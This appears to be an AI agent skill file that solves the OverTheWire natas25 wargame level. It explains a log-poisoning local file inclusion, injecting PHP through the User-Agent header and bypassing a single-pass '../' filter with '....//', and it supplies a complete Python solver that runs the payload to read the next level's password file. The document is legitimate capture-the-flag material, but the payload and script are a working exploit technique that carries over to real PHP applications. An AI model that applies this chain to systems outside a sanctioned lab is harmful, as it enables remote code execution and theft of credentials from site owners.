---
name: natas-25
description: Use when solving OverTheWire natas25: given natas25 credentials, exploit the log-poisoning LFI — inject a PHP payload via the User-Agent header (logged to a per-session file) then include that log through the lang parameter using "....//" to bypass the single-pass "../" filter, printing the natas26 password.
---

# natas25

## Weakness
`setLanguage()` does `include("language/" . $_REQUEST["lang"])`. `safeinclude()` tries
to block path traversal by stripping `../` with a **single-pass** `str_replace("../","")`
and aborts if the filename contains `natas_webpass`. But the app also logs **every
request's `User-Agent`** verbatim into `/var/www/natas/natas25/logs/natas25_<session_id>.log`.

So: poison that log with PHP code in the `User-Agent`, then make `lang` include the log
file. The `natas_webpass` filter only inspects the lang **filename** (not the logged UA),
and the single-pass filter is defeated because `str_replace("../","")` turns `....//` into
`../` (it removes the inner `../`, leaving the outer dots+slash). The included log executes
the payload, which reads `/etc/natas_webpass/natas26`.

## Solve
Run the solver with the natas25 password:

```
python3 solve.py <natas25_password>
```

It:
1. GETs the page once to obtain a server-issued `PHPSESSID` (so the log filename matches `session_id()`).
2. Sends one request with that cookie, `User-Agent: <?php echo "STARTpw".file_get_contents("/etc/natas_webpass/natas26")."ENDpw"; ?>`, and `lang=....//logs/natas25_<sid>.log`. The same request logs the UA and then includes the log, executing the payload.
3. Prints the natas26 password found between the `STARTpw`/`ENDpw` markers.

`solve.py`:

```python
#!/usr/bin/env python3
import sys, re, urllib.request, urllib.parse, base64

PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas25_password>")
BASE = 'http://natas25.natas.labs.overthewire.org/'
AUTH = base64.b64encode(f'natas25:{PW}'.encode()).decode()
PAYLOAD = '<?php echo "STARTpw".file_get_contents("/etc/natas_webpass/natas26")."ENDpw"; ?>'

def send(url, cookie=None, ua='Mozilla/5.0'):
    r = urllib.request.Request(url)
    r.add_header('Authorization', 'Basic ' + AUTH)
    r.add_header('User-Agent', ua)
    if cookie:
        r.add_header('Cookie', f'PHPSESSID={cookie}')
    for _ in range(4):
        try:
            resp = urllib.request.urlopen(r, timeout=15)
            return resp, resp.read().decode(errors='replace')
        except Exception:
            pass
    return None, ''

resp, _ = send(BASE)
sid = None
if resp:
    m = re.search(r'PHPSESSID=([^;]+)', resp.headers.get('Set-Cookie', ''))
    sid = m.group(1) if m else None
if not sid:
    sid = 'solvesess25'

lang = '....//logs/natas25_%s.log' % sid
url  = BASE + '?' + urllib.parse.urlencode({'lang': lang})
_, body = send(url, cookie=sid, ua=PAYLOAD)

m = re.search(r'STARTpw(.*?)ENDpw', body, re.S)
print(m.group(1).strip() if m else 'NOT FOUND')
```

## Notes
- Must run from a host that can reach `*.natas.labs.overthewire.org` (the user's desktop x1c, not the box).
- Derives the password live; nothing is hardcoded.
